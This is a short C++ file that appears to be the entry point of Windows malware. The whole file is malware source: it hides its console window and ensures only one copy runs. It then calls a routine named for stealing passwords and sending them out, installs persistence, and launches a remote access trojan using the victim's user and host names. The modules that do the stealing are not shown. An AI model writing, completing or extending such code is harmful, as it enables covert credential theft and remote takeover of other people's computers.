#include <windows.h>
#include <gdiplus.h>

#include "config.h"
#include "modules/sysinfo.h"
#include "modules/stealpass.h"
#include "modules/rat.h"

#pragma comment(lib, "gdiplus.lib")

int WINAPI WinMain(HINSTANCE, HINSTANCE, LPSTR, int) {
    ShowWindow(GetConsoleWindow(), SW_HIDE);
    FreeConsole();
    if (!ClaimRatInstance()) return 0;

    ULONG_PTR gpToken = 0;
    Gdiplus::GdiplusStartupInput gpsi;
    Gdiplus::GdiplusStartup(&gpToken, &gpsi, nullptr);

    SysData sys = RunStealPassAndExfil();

    InstallRatPersistence();
    RunRat(sys.user, sys.host);
    if (gpToken) Gdiplus::GdiplusShutdown(gpToken);
    return 0;
}
